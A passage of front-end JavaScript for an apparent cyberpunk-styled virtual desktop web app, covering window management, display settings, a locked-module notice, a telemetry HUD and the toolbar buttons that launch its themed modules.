        vOpenWindows.forEach((wObj, wId) => {
          const pid = pIdx++;
          procList.appendChild(
            SEC.el('div', { className: 'cmd-data-row' }, [
              SEC.el('div', { className: 'cmd-action-row' }, [
                buildHudSvgIcon(wId, 'sm', wObj.def.tone),
                SEC.el('strong', { text: `PID ${pid} • ${wObj.def.label.toUpperCase()} [${wObj.minimized ? 'MINIMIZED' : 'RUNNING'}]` }),
                SEC.el('button', {
                  type: 'button',
                  className: 'cmd-mini-btn',
                  text: 'FOCUS',
                  onClick: () => {
                    wObj.minimized = false;
                    wObj.el.classList.remove('is-minimized');
                    vWinZ += 1;
                    wObj.el.style.zIndex = String(vWinZ);
                    renderVTaskbarPills();
                  }
                }),
                SEC.el('button', {
                  type: 'button',
                  className: 'cmd-mini-btn cmd-mini-btn--amber',
                  text: 'END TASK',
                  onClick: () => {
                    closeVirtualWindowById(wId);
                    if (wId !== 'vtaskmgr' && bodyEl.isConnected) populateVirtualWindowBody('vtaskmgr', bodyEl, winObjRef);
                  }
                })
              ])
            ])
          );
        });
        bodyEl.appendChild(procList);
        return;
      }

      if (appId === 'vdisplay-cfg') {
        const resSelect = SEC.el('select', {
          id: 'cmd-vdisp-res-select',
          className: 'cmd-setting-select',
          onChange: (e) => {
            vDispCfg.resolution = e.target.value;
            saveVDispCfg();
            applyVDisplayConfigToDom();
            playDeckSfx('tty-exec');
          }
        }, VDISP_RESOLUTIONS.map((r) => {
          const opt = SEC.el('option', { value: r.id, text: r.label });
          if (vDispCfg.resolution === r.id) opt.selected = true;
          return opt;
        }));

        const scaleLbl = SEC.el('strong', { text: `${vDispCfg.scale}%` });
        const scaleRange = SEC.el('input', {
          type: 'range', min: '80', max: '120', step: '5', value: String(vDispCfg.scale),
          onInput: (e) => { vDispCfg.scale = Number(e.target.value); scaleLbl.textContent = `${vDispCfg.scale}%`; saveVDispCfg(); applyVDisplayConfigToDom(); }
        });

        const brtLbl = SEC.el('strong', { text: `${vDispCfg.brightness}%` });
        const brtRange = SEC.el('input', {
          type: 'range', min: '60', max: '120', step: '5', value: String(vDispCfg.brightness),
          onInput: (e) => { vDispCfg.brightness = Number(e.target.value); brtLbl.textContent = `${vDispCfg.brightness}%`; saveVDispCfg(); applyVDisplayConfigToDom(); }
        });

        const conLbl = SEC.el('strong', { text: `${vDispCfg.contrast}%` });
        const conRange = SEC.el('input', {
          type: 'range', min: '85', max: '120', step: '5', value: String(vDispCfg.contrast),
          onInput: (e) => { vDispCfg.contrast = Number(e.target.value); conLbl.textContent = `${vDispCfg.contrast}%`; saveVDispCfg(); applyVDisplayConfigToDom(); }
        });

        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: 'CYBERDECK OS // DISPLAY RESOLUTION & MONITOR ADJUSTMENTS' }));
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-card' }, [
            SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Display Resolution' }), resSelect]),
            SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Desktop UI Scale' }), scaleRange, scaleLbl]),
            SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Monitor Brightness' }), brtRange, brtLbl]),
            SEC.el('div', { className: 'cmd-setting-row' }, [SEC.el('span', { text: 'Display Contrast' }), conRange, conLbl]),
            SEC.el('div', { className: 'cmd-setting-row' }, [
              SEC.el('span', { text: 'Night Light Warm Filter' }),
              SEC.el('button', {
                type: 'button',
                className: `cmd-mini-btn${vDispCfg.nightLight ? ' cmd-mini-btn--ok is-active' : ''}`,
                text: vDispCfg.nightLight ? 'ON' : 'OFF',
                onClick: () => { vDispCfg.nightLight = !vDispCfg.nightLight; saveVDispCfg(); applyVDisplayConfigToDom(); populateVirtualWindowBody('vdisplay-cfg', bodyEl, winObjRef); }
              })
            ]),
            SEC.el('div', { className: 'cmd-setting-row' }, [
              SEC.el('span', { text: 'Right-Side Conky Telemetry HUD' }),
              SEC.el('button', {
                type: 'button',
                className: `cmd-mini-btn${vDispCfg.showConky ? ' cmd-mini-btn--ok is-active' : ''}`,
                text: vDispCfg.showConky ? 'VISIBLE' : 'HIDDEN',
                onClick: () => { vDispCfg.showConky = !vDispCfg.showConky; saveVDispCfg(); applyVDisplayConfigToDom(); populateVirtualWindowBody('vdisplay-cfg', bodyEl, winObjRef); }
              })
            ])
          ])
        );
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn cmd-mini-btn--amber',
              text: '↻ RESET DISPLAY DEFAULTS',
              onClick: () => {
                vDispCfg = { resolution: 'auto', scale: 100, brightness: 100, contrast: 100, nightLight: false, showConky: true, theme: 'neon-apex', transition: 'android' };
                saveVDispCfg();
                applyVDisplayConfigToDom();
                populateVirtualWindowBody('vdisplay-cfg', bodyEl, winObjRef);
                playDeckSfx('tty-auth-ok');
              }
            }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '🖼 BACKGROUND STUDIO', onClick: () => { vBgStudioOpen = true; vBgStudioEl.classList.remove('is-hidden'); } })
          ])
        );
        return;
      }

      if (appId === 'vhud-security') {
        const checks = SEC.runDiagnostics();
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: `ZERO-LEAK SECURITY HUD DRAWER (${checks.length} VERIFIED CHECKS)` }));
        const card = SEC.el('div', { className: 'cmd-deck-card' });
        checks.forEach((c) => card.appendChild(kv(`[${c.status}] ${c.name}`, c.detail)));
        bodyEl.appendChild(card);
      }
    }

    function closeVirtualWindowById(appId) {
      const winObj = vOpenWindows.get(appId);
      if (!winObj) return;
      if (appId === 'vworld' && global.FS_WORLD && typeof global.FS_WORLD.unmountFromVirtualDisplay === 'function') {
        global.FS_WORLD.unmountFromVirtualDisplay(true);
      }
      if (winObj.el && winObj.el.isConnected) winObj.el.remove();
      vOpenWindows.delete(appId);
      renderVTaskbarPills();
      saveVDisplaySessionState();
    }

    function launchVirtualApp(appId) {
      const def = V_APP_DEFS.find((d) => d.id === appId);
      if (!def) return null;
      if (!isVAdmin() && !VISITOR_ALLOWED_VAPPS.has(appId)) {
        playDeckSfx('tty-deny');
        showToast(`${def.label} is sealed in Sector Mirage.`);
        const lockKey = 'vlock-notice';
        if (vOpenWindows.has(lockKey)) {
          const ex = vOpenWindows.get(lockKey);
          ex.minimized = false;
          ex.el.classList.remove('is-minimized');
          vWinZ += 1;
          ex.el.style.zIndex = String(vWinZ);
          ex.bodyEl.textContent = '';
          ex.bodyEl.appendChild(SEC.el('div', { className: 'cmd-vcctv-lock' }, [
            SEC.el('div', { className: 'cmd-vcctv-lock__title', text: `🔒 SECTOR SEALED — ${def.label.toUpperCase()}` }),
            SEC.el('div', { className: 'cmd-vcctv-lock__desc', text: 'This module belongs to sealed inner sectors beyond Sector Mirage. Active Sector Mirage modules include CyberBrowser v3.5, Cyber Anonymous Mode, Cyber CCTV (6 Live Public Cams), My Leak Check, WORLD 3D, Control Center & Utilities. Continue climbing the 5-Quest CTF Campaign inside TerminalDeck ("quests").' })
          ]));
          return ex;
        }
        const lb = SEC.el('div', { className: 'cmd-vwin__body' }, [
          SEC.el('div', { className: 'cmd-vcctv-lock' }, [
            SEC.el('div', { className: 'cmd-vcctv-lock__title', text: `🔒 SECTOR SEALED — ${def.label.toUpperCase()}` }),
            SEC.el('div', { className: 'cmd-vcctv-lock__desc', text: 'This module belongs to sealed inner sectors beyond Sector Mirage. Active Sector Mirage modules include CyberBrowser v3.5, Cyber Anonymous Mode, Cyber CCTV (6 Live Public Cams), My Leak Check, WORLD 3D, Control Center & Utilities. Continue climbing the 5-Quest CTF Campaign inside TerminalDeck ("quests").' })
          ])
        ]);
        vWinZ += 1;
        const lObj = { id: lockKey, def: { id: lockKey, label: 'Sector Sealed', tone: 'amber', w: 480, h: 240 }, el: null, bodyEl: lb, minimized: false, maximized: false };
        const lHead = SEC.el('div', { className: 'cmd-vwin__head' }, [
          SEC.el('span', { className: 'cmd-vwin__titlewrap', text: '🔒 SECTOR SEALED // SECTOR MIRAGE' }),
          SEC.el('button', { type: 'button', className: 'cmd-vwin__btn cmd-vwin__btn--close', text: '×', onClick: () => closeVirtualWindowById(lockKey) })
        ]);
        const lEl = SEC.el('section', { className: 'cmd-vwin' }, [lHead, lb]);
        lEl.style.left = '90px';
        lEl.style.top = '70px';
        lEl.style.width = '480px';
        lEl.style.height = '240px';
        lEl.style.zIndex = String(vWinZ);
        lObj.el = lEl;
        vOpenWindows.set(lockKey, lObj);
        vDesktopEl.appendChild(lEl);
        renderVTaskbarPills();
        return lObj;
      }
      playDeckSfx('open');

      if (vOpenWindows.has(appId)) {
        const existing = vOpenWindows.get(appId);
        existing.minimized = false;
        existing.el.classList.remove('is-minimized');
        vWinZ += 1;
        existing.el.style.zIndex = String(vWinZ);
        if (appId === 'vworld') {
          if (global.FS_WORLD && typeof global.FS_WORLD.resize === 'function') setTimeout(() => global.FS_WORLD.resize(), 80);
        } else {
          populateVirtualWindowBody(appId, existing.bodyEl, existing);
        }
        renderVTaskbarPills();
        return existing;
      }

      const bodyEl = SEC.el('div', { className: 'cmd-vwin__body' });
      const winObj = { id: appId, def, el: null, bodyEl, minimized: false, maximized: false };

      const headCtrls = [];
      if (appId === 'vworld') {
        headCtrls.push(
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: '⬈ POP OUT',
            title: 'Pop WORLD 3D out to Standalone Full Window',
            onClick: (e) => {
              e.stopPropagation();
              closeVirtualWindowById('vworld');
              closeOverlay(overlay);
              if (global.FS_WORLD) global.FS_WORLD.open();
            }
          })
        );
      }
      headCtrls.push(
        SEC.el('button', {
          type: 'button',
          className: 'cmd-vwin__btn',
          text: '─',
          title: 'Minimize to Virtual Taskbar',
          onClick: (e) => {
            e.stopPropagation();
            winObj.minimized = true;
            winObj.el.classList.add('is-minimized');
            renderVTaskbarPills();
          }
        }),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-vwin__btn',
          text: '□',
          title: 'Maximize / Restore Window',
          onClick: (e) => {
            e.stopPropagation();
            winObj.maximized = !winObj.maximized;
            winObj.el.classList.toggle('is-maximized', winObj.maximized);
            if (appId === 'vworld' && global.FS_WORLD && typeof global.FS_WORLD.resize === 'function') {
              setTimeout(() => global.FS_WORLD.resize(), 90);
            }
          }
        }),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-vwin__btn cmd-vwin__btn--close',
          text: '×',
          title: 'Close Window',
          onClick: (e) => {
            e.stopPropagation();
            closeVirtualWindowById(appId);
          }
        })
      );

      const headEl = SEC.el('div', { className: 'cmd-vwin__head' }, [
        SEC.el('span', { className: 'cmd-vwin__titlewrap' }, [
          buildHudSvgIcon(appId, 'sm', def.tone),
          SEC.el('span', { text: `${def.label.toUpperCase()} ${def.ver || 'v3.1'} // ${appId === 'vworld' ? 'GOD\'S EYE 3D OSINT' : def.cat === 'hud' ? 'HUD PANEL DRAWER' : 'VIRTUAL OS APP'}` })
        ]),
        SEC.el('div', { className: 'cmd-vwin__ctrls' }, headCtrls)
      ]);
      headEl.addEventListener('dblclick', (e) => {
        if (e.target.closest('button')) return;
        winObj.maximized = !winObj.maximized;
        winObj.el.classList.toggle('is-maximized', winObj.maximized);
        if (appId === 'vworld' && global.FS_WORLD && typeof global.FS_WORLD.resize === 'function') {
          setTimeout(() => global.FS_WORLD.resize(), 90);
        }
      });

      const winEl = SEC.el('article', {
        className: 'cmd-vwin',
        dataset: { vapp: appId }
      }, [headEl, bodyEl]);
      winObj.el = winEl;

      const dRect = vDesktopEl.getBoundingClientRect();
      const deskW = Math.max(460, dRect.width || 760);
      const deskH = Math.max(300, dRect.height || 460);
      const ww = Math.min(def.w, deskW - (appId === 'vworld' ? 24 : 110));
      const wh = Math.min(def.h, deskH - 22);
      const off = appId === 'vworld' ? 10 : (vWinCascade % 5) * 26;
      vWinCascade += 1;
      vWinZ += 1;
      const isCompactMob = isCompactViewport();
      if (isCompactMob) {
        winObj.maximized = true;
        winEl.classList.add('is-maximized');
      } else {
        winEl.style.left = `${Math.max(appId === 'vworld' ? 12 : 96, Math.min(deskW - ww - 8, (appId === 'vworld' ? 96 : 108) + off))}px`;
        winEl.style.top = `${Math.max(8, Math.min(deskH - wh - 8, 12 + off))}px`;
        winEl.style.width = `${ww}px`;
        winEl.style.height = `${wh}px`;
      }
      winEl.style.zIndex = String(vWinZ);

      // Focus + Smooth Magnetic Window-to-Window Snapping & OS Aero-Snap (Left/Right Half + Top Maximize!)
      winEl.addEventListener('pointerdown', () => {
        vWinZ += 1;
        winEl.style.zIndex = String(vWinZ);
      });
      let vDrag = null;
      let vSnapZone = '';
      headEl.addEventListener('pointerdown', (e) => {
        if (e.target.closest('button') || winObj.maximized) return;
        const parentR = vDesktopEl.getBoundingClientRect();
        const wr = winEl.getBoundingClientRect();
        vDrag = { dx: e.clientX - wr.left, dy: e.clientY - wr.top, px: parentR.left, py: parentR.top, pw: parentR.width, ph: parentR.height, ww: wr.width, wh: wr.height };
        vSnapZone = '';
        try { headEl.setPointerCapture(e.pointerId); } catch (_e) { /* ignore */ }
      });
      headEl.addEventListener('pointermove', (e) => {
        if (!vDrag) return;
        const relX = e.clientX - vDrag.px;
        const relY = e.clientY - vDrag.py;
        let nx = Math.max(4, Math.min(vDrag.pw - 120, relX - vDrag.dx));
        let ny = Math.max(4, Math.min(vDrag.ph - 44, relY - vDrag.dy));

        // Magnetic Window-to-Window Edge Snapping inside Virtual Desktop!
        const VSNAP = 14;
        const VSEAM = 6;
        vOpenWindows.forEach((otherObj, otherId) => {
          if (otherId === appId || otherObj.minimized || otherObj.maximized) return;
          const ol = parseFloat(otherObj.el.style.left) || 0;
          const ot = parseFloat(otherObj.el.style.top) || 0;
          const ow = otherObj.el.offsetWidth || 300;
          const oh = otherObj.el.offsetHeight || 200;
          if (Math.abs(nx - (ol + ow + VSEAM)) < VSNAP) nx = ol + ow + VSEAM;
          else if (Math.abs((nx + vDrag.ww) - (ol - VSEAM)) < VSNAP) nx = ol - vDrag.ww - VSEAM;
          else if (Math.abs(nx - ol) < VSNAP) nx = ol;
          if (Math.abs(ny - (ot + oh + VSEAM)) < VSNAP) ny = ot + oh + VSEAM;
          else if (Math.abs((ny + vDrag.wh) - (ot - VSEAM)) < VSNAP) ny = ot - vDrag.wh - VSEAM;
          else if (Math.abs(ny - ot) < VSNAP) ny = ot;
        });
        winEl.style.left = `${Math.round(nx)}px`;
        winEl.style.top = `${Math.round(ny)}px`;

        // Real OS Aero-Snap Edge Zone Preview (Top=Max, Left=Left 50%, Right=Right 50%)
        if (relY < 16) {
          vSnapZone = 'max';
          vSnapPreviewEl.style.left = '6px'; vSnapPreviewEl.style.top = '6px';
          vSnapPreviewEl.style.width = `${Math.round(vDrag.pw - 12)}px`; vSnapPreviewEl.style.height = `${Math.round(vDrag.ph - 12)}px`;
          vSnapPreviewEl.classList.add('is-visible');
        } else if (relX < 24) {
          vSnapZone = 'left';
          vSnapPreviewEl.style.left = '6px'; vSnapPreviewEl.style.top = '6px';
          vSnapPreviewEl.style.width = `${Math.round(vDrag.pw * 0.5 - 10)}px`; vSnapPreviewEl.style.height = `${Math.round(vDrag.ph - 12)}px`;
          vSnapPreviewEl.classList.add('is-visible');
        } else if (relX > vDrag.pw - 24) {
          vSnapZone = 'right';
          vSnapPreviewEl.style.left = `${Math.round(vDrag.pw * 0.5 + 4)}px`; vSnapPreviewEl.style.top = '6px';
          vSnapPreviewEl.style.width = `${Math.round(vDrag.pw * 0.5 - 10)}px`; vSnapPreviewEl.style.height = `${Math.round(vDrag.ph - 12)}px`;
          vSnapPreviewEl.classList.add('is-visible');
        } else {
          vSnapZone = '';
          vSnapPreviewEl.classList.remove('is-visible');
        }
      });
      const finishVDrag = () => {
        if (!vDrag) return;
        const zone = vSnapZone;
        const pw = vDrag.pw;
        const ph = vDrag.ph;
        vDrag = null;
        vSnapZone = '';
        vSnapPreviewEl.classList.remove('is-visible');
        if (zone === 'max') {
          winObj.maximized = true;
          winEl.classList.add('is-maximized');
        } else if (zone === 'left') {
          winEl.style.left = '6px'; winEl.style.top = '6px';
          winEl.style.width = `${Math.round(pw * 0.5 - 10)}px`; winEl.style.height = `${Math.round(ph - 12)}px`;
        } else if (zone === 'right') {
          winEl.style.left = `${Math.round(pw * 0.5 + 4)}px`; winEl.style.top = '6px';
          winEl.style.width = `${Math.round(pw * 0.5 - 10)}px`; winEl.style.height = `${Math.round(ph - 12)}px`;
        }
        if (zone && appId === 'vworld' && global.FS_WORLD && typeof global.FS_WORLD.resize === 'function') {
          setTimeout(() => global.FS_WORLD.resize(), 80);
        }
      };
      headEl.addEventListener('pointerup', finishVDrag);
      headEl.addEventListener('pointercancel', finishVDrag);

      vDesktopEl.appendChild(winEl);
      vOpenWindows.set(appId, winObj);
      populateVirtualWindowBody(appId, bodyEl, winObj);
      renderVTaskbarPills();
      saveVDisplaySessionState();
      if (appId === 'vhud-threats' && !cachedThreatFeed) fetchThreatsForDeck().then(() => populateVirtualWindowBody('vhud-threats', bodyEl, winObj));
      if (appId === 'vhud-sats' && !cachedSatFeed) fetchSatellitesForDeck().then(() => populateVirtualWindowBody('vhud-sats', bodyEl, winObj));
      return winObj;
    }

    function ensureDefaultVirtualWindows() {
      if (vDisplayInitDone) return;
      vDisplayInitDone = true;
      launchVirtualApp('vhud-sysmon');
    }

    function syncVDisplayTray(locTimeStr, dateObj) {
      if (!vDisplayVisible) return;
      const d = dateObj || new Date();
      const isoDate = `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
      vTrayClockEl.textContent = locTimeStr;
      vTrayDateEl.textContent = isoDate;
      vLockTimeEl.textContent = locTimeStr;

      const si = hostAuthState.sysinfo;
      const cpuPct = si ? Math.max(1, Math.min(100, Number(si.cpuLoadPct) || 12)) : Math.max(8, Math.min(68, Math.round(62 - (global.FS_HOLO ? global.FS_HOLO.getFps() : 60) * 0.65)));
      const ramPct = si ? Math.max(1, Math.min(100, Number(si.memUsedPct) || 35)) : 34;
      vTrayStatsEl.textContent = `CPU ${cpuPct}% • RAM ${ramPct}%`;
      vTrayNetLbl.textContent = navigator.onLine ? 'WI-FI LIVE' : 'OFFLINE';

      // Sync Right-Side Conky HUD Overlay in real time (reflects Active Cyber Anonymous Mode live!)
      vConkyClock.textContent = locTimeStr;
      vConkyDate.textContent = `${isoDate} • ${d.toISOString().slice(11, 19)} UTC`;
      vConkyHostVal.textContent = vAnonState.active
        ? `${vAnonState.hostname.toUpperCase()} [ANON]`
        : (si ? `${si.hostname.toUpperCase()} (${si.username})` : (isVAdmin() ? 'CYBERDECK-OPERATIVE' : 'MIRAGE@FS-OS'));
      vConkyKernelVal.textContent = si ? `${si.osType} ${si.osRelease}` : 'FS-OS CyberDeckOS 6.12';
      vConkyUpVal.textContent = si ? `${Math.floor(si.uptimeSec / 3600)}h ${Math.floor((si.uptimeSec % 3600) / 60)}m` : `${Math.floor(performance.now() / 1000)}s`;
      vConkyCpuVal.textContent = si ? `${cpuPct}% (${si.cpuCores}C)` : `${cpuPct}%`;
      vConkyCpuFill.style.width = `${cpuPct}%`;
      vConkyRamVal.textContent = si ? `${si.memUsedGb}/${si.memTotalGb}GB (${ramPct}%)` : `${ramPct}%`;
      vConkyRamFill.style.width = `${ramPct}%`;

      const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { viewerIp: '127.0.0.1' };
      const primaryNic = (si?.networkInterfaces || []).find((n) => !n.internal && /wi-?fi|wlan|eth/i.test(n.name)) || (si?.networkInterfaces || []).find((n) => !n.internal);
      vConkyWifiVal.textContent = vAnonState.active
        ? `ANON SHIELD [${vAnonState.code}]`
        : (navigator.onLine ? (primaryNic ? `${primaryNic.name}` : 'ONLINE') : 'OFFLINE');
      const livePubIp = (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip && /^(\d{1,3}\.){3}\d{1,3}$|^[0-9a-f:]{6,}$/i.test(ctfVisitorNet.ip))
        ? ctfVisitorNet.ip
        : (/^(\d{1,3}\.){3}\d{1,3}$|^[0-9a-f:]{6,}$/i.test(String(net.viewerIp || '')) ? net.viewerIp : '');
      const livePubIsp = (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.isp)
        ? `${ctfVisitorNet.isp}${ctfVisitorNet.loc ? ` (${ctfVisitorNet.loc})` : ''}`
        : (net.viewerIsp || (lastScanResult?.network?.isp) || 'DIRECT ISP');
      vConkyLanIpVal.textContent = vAnonState.active
        ? `${vAnonState.maskedIp} [MASK]`
        : (primaryNic ? primaryNic.address : (livePubIp || 'SYNCING...'));
      vConkyIspVal.textContent = vAnonState.active
        ? `CYBER ANON // ${vAnonState.exitLabel}`
        : livePubIsp;
      const satsCount = (Array.isArray(cachedSatFeed) && cachedSatFeed.length) ? cachedSatFeed.length : 322;
      const iocCount = cachedThreatFeed?.liveAttacks?.length || 109;
      vConkySatsVal.textContent = `${satsCount} LIVE`;
      vConkyIocsVal.textContent = `${iocCount}+ IOCs`;
      vConkyMobileTxt.textContent = vAnonState.active
        ? `CONKY v3.5.2 • ${locTimeStr} • CPU ${cpuPct}% • RAM ${ramPct}% • 🛡 ${vAnonState.profileId}`
        : `CONKY v3.5.2 • ${locTimeStr} • CPU ${cpuPct}% • RAM ${ramPct}% • ${navigator.onLine ? 'ONLINE' : 'OFFLINE'}`;
      if (vNetPopOpen) renderVNetPopContent();
    }

    vBezelThemeSelect = SEC.el('select', {
      id: 'cmd-vscreen-theme-select',
      className: 'cmd-setting-select cmd-vtheme-sel',
      title: 'Switch CyberDeckOS V-Display Live Theme',
      onChange: (e) => {
        vDispCfg.theme = e.target.value;
        vDesktopEl.classList.remove('has-custom-bg');
        saveVDispCfg();
        applyVDisplayConfigToDom();
        playDeckSfx('tty-exec');
      }
    }, V_WALLS.map((t) => {
      const o = SEC.el('option', { value: t, text: `THEME: ${t.toUpperCase().replace('-', ' ')}` });
      if (vDispCfg.theme === t) o.selected = true;
      return o;
    }));

    const vDisplayEl = SEC.el('section', {
      id: 'hud-cmd-vdisplay',
      className: 'cmd-vdisplay-shell is-hidden',
      dataset: { vtrans: vDispCfg.transition || 'android' },
      'aria-label': 'CyberDeckOS Virtual Screen Display Desktop'
    }, [
      SEC.el('div', { className: 'cmd-vscreen-bezel' }, [
        SEC.el('div', { className: 'hud-window__titlegroup' }, [
          SEC.el('span', { className: 'hud-diode hud-diode--emerald' }),
          SEC.el('span', { text: 'CYBERDECK OS v12.2 // V-DISPLAY • ALL APPS UP-TO-DATE' })
        ]),
        SEC.el('div', { className: 'cmd-action-row' }, [
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-conky-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Toggle CyberConky v3.5.2 Live Telemetry HUD (Desktop & Mobile)',
            onClick: () => {
              if (isCompactViewport()) {
                vConkyEl.classList.remove('is-hidden');
                vConkyEl.classList.toggle('is-mobile-open');
              } else {
                vDispCfg.showConky = !vDispCfg.showConky;
                saveVDispCfg();
                applyVDisplayConfigToDom();
              }
              playDeckSfx('tty-key');
            }
          }, [buildHudSvgIcon('vhud-sysmon', 'sm', 'emerald'), SEC.el('span', { text: ' CONKY' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-leak-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            title: '1-Click My Identity, IP, ISP, WebRTC, Fingerprint & GPS Leak Inspector',
            onClick: () => launchVirtualApp('vleak')
          }, [buildHudSvgIcon('vleak', 'sm', 'amber'), SEC.el('span', { text: ' LEAK CHECK' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-browser-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Open Built-In Multi-Tab CyberBrowser v3.3 (Live Search & Reader) Inside Virtual Display',
            onClick: () => launchVirtualApp('vbrowser')
          }, [buildHudSvgIcon('vbrowser', 'sm', 'emerald'), SEC.el('span', { text: ' BROWSER' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-cctv-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Open Cyber CCTV (Visitor: 6 Live Public Cams • Admin: 90+ Global Matrix)',
            onClick: () => launchVirtualApp('vcctv')
          }, [buildHudSvgIcon('vcctv', 'sm', 'emerald'), SEC.el('span', { text: ' CCTV' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-anon-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            title: 'Open Cyber Anonymous Mode — Switch & Rotate Live Session Identity',
            onClick: () => launchVirtualApp('vanon')
          }, [buildHudSvgIcon('vanon', 'sm', 'amber'), SEC.el('span', { text: ' ANON' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-world-btn',
            className: 'cmd-mini-btn cmd-mini-btn--ok',
            title: 'Run Live God\'s Eye Real 3D Spherical Earth Inside Virtual Screen Display',
            onClick: () => launchVirtualWorldTool('', 'satellite-3d')
          }, [buildHudSvgIcon('vworld', 'sm', 'emerald'), SEC.el('span', { text: ' WORLD 3D' })]),
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-wof-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            title: 'Open Official Wall of Fame — Verified Cybersecurity Biographies & Live Challenger Ranks (Zero IP Leak)',
            onClick: () => launchVirtualApp('vwof')
          }, [buildHudSvgIcon('vwof', 'sm', 'amber'), SEC.el('span', { text: ' WALL OF FAME' })]),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            title: 'Open 32 CyberAudit Studio WebSec & Network Analyzer',
            onClick: () => launchVirtualApp('vaudit')
          }, [buildHudSvgIcon('vaudit', 'sm', 'emerald'), SEC.el('span', { text: ' AUDIT' })]),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            title: 'Open 22 Control Center (Themes, AndroidOS Transitions & Comfort Scale)',
            onClick: () => launchVirtualApp('vcontrol')
          }, [buildHudSvgIcon('vcontrol', 'sm', ''), SEC.el('span', { text: ' CTRL' })]),
          vBezelThemeSelect,
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-bg-btn',
            className: 'cmd-mini-btn',
            title: 'Upload Custom Image (.png/.jpg/.jpeg) or Looping Video (.mp4) Background for Virtual Screen',
            onClick: (e) => {
              e.stopPropagation();
              vBgStudioOpen = !vBgStudioOpen;
              vBgStudioEl.classList.toggle('is-hidden', !vBgStudioOpen);
            }
          }, [buildHudSvgIcon('vbg', 'sm', ''), SEC.el('span', { text: ' BG' })]),
          vBezelResBtn,
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: 'TILE',
            title: 'Tile Open Virtual Windows Side-by-Side',
            onClick: () => tileVirtualWindows()
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-mini-btn',
            text: 'KBD',
            title: 'Toggle Mechanical RGB Keyboard over Virtual Display',
            onClick: () => toggleFloatingKeyboard()
          }),
          vBezelFullBtn,
          SEC.el('button', {
            type: 'button',
            id: 'cmd-vscreen-hide-btn',
            className: 'cmd-mini-btn cmd-mini-btn--amber',
            text: 'HIDE ×',
            title: 'Hide Optional Virtual Screen Display',
            onClick: () => toggleVirtualDisplay(false)
          })
        ])
      ]),
      vStageEl,
      vBgStudioEl,
      vTrayVolPopEl,
      vTrayNetPopEl,
      vStartMenuEl,
      vLockScreenEl,
      vBootOverlayEl,
      SEC.el('div', { className: 'cmd-vtaskbar' }, [
        vTaskbarPillsEl,
        SEC.el('div', { className: 'cmd-vtaskbar__tray' }, [
          vTrayAnonBtn,
          vTrayStatsEl,
          vTrayNetBtn,
          vTrayVolBtn,
          vTrayDateEl,
          vTrayClockEl
        ])
      ])
    ]);
    syncAnonEverywhere();
    renderVTaskbarPills();
    applyVDisplayConfigToDom();

    function setVDisplayFullscreen(full) {
      vDisplayFull = Boolean(full);
      vDisplayVisible = true;
      vDisplayEl.classList.remove('is-hidden');
      vDisplayEl.classList.toggle('is-fullscreen', vDisplayFull);
      vBezelFullBtn.textContent = vDisplayFull ? '◧ EXIT FULL' : '⛶ FULL MODE';
      topVDisplayBtn.classList.add('is-active');
      if (vDisplayFull) {
        overlay.appendChild(vDisplayEl);
        if (stageWrap) stageWrap.classList.add('is-vdisp-mobile-hidden');
        if (isVAdmin() && !isCompactViewport()) ensureDefaultVirtualWindows();
      } else {
        if (!isVAdmin()) {
          toggleVirtualDisplay(false);
          return;
        }
        if (stageWrap) stageWrap.classList.remove('is-vdisp-mobile-hidden');
        if (vDisplayEl.parentNode === overlay) overlay.removeChild(vDisplayEl);
        if (activeDeckTab === 'vdisplay') {
          renderCompanionBody();
        }
      }
      requestAnimationFrame(() => applyVDisplayConfigToDom());
      saveVDisplaySessionState();
      playDeckSfx(vDisplayFull ? 'open' : 'tty-exec');
    }

    function toggleVirtualDisplay(forceShow, forceFull, forceBoot) {
      const wantShow = typeof forceShow === 'boolean' ? forceShow : !vDisplayVisible;
      if (!wantShow) {
        saveVDisplaySessionState(false);
        vDisplayVisible = false;
        vDisplayFull = false;
        vStartMenuOpen = false;
        vVolPopOpen = false;
        vNetPopOpen = false;
        finishVirtualOsBoot();
        if (stageWrap) stageWrap.classList.remove('is-vdisp-mobile-hidden');
        vStartMenuEl.classList.add('is-hidden');
        vTrayVolPopEl.classList.add('is-hidden');
        vTrayNetPopEl.classList.add('is-hidden');
        vStartBtn.classList.remove('is-active');
        vDisplayEl.classList.remove('is-fullscreen');
        vDisplayEl.classList.add('is-hidden');
        if (vDisplayEl.parentNode === overlay) overlay.removeChild(vDisplayEl);
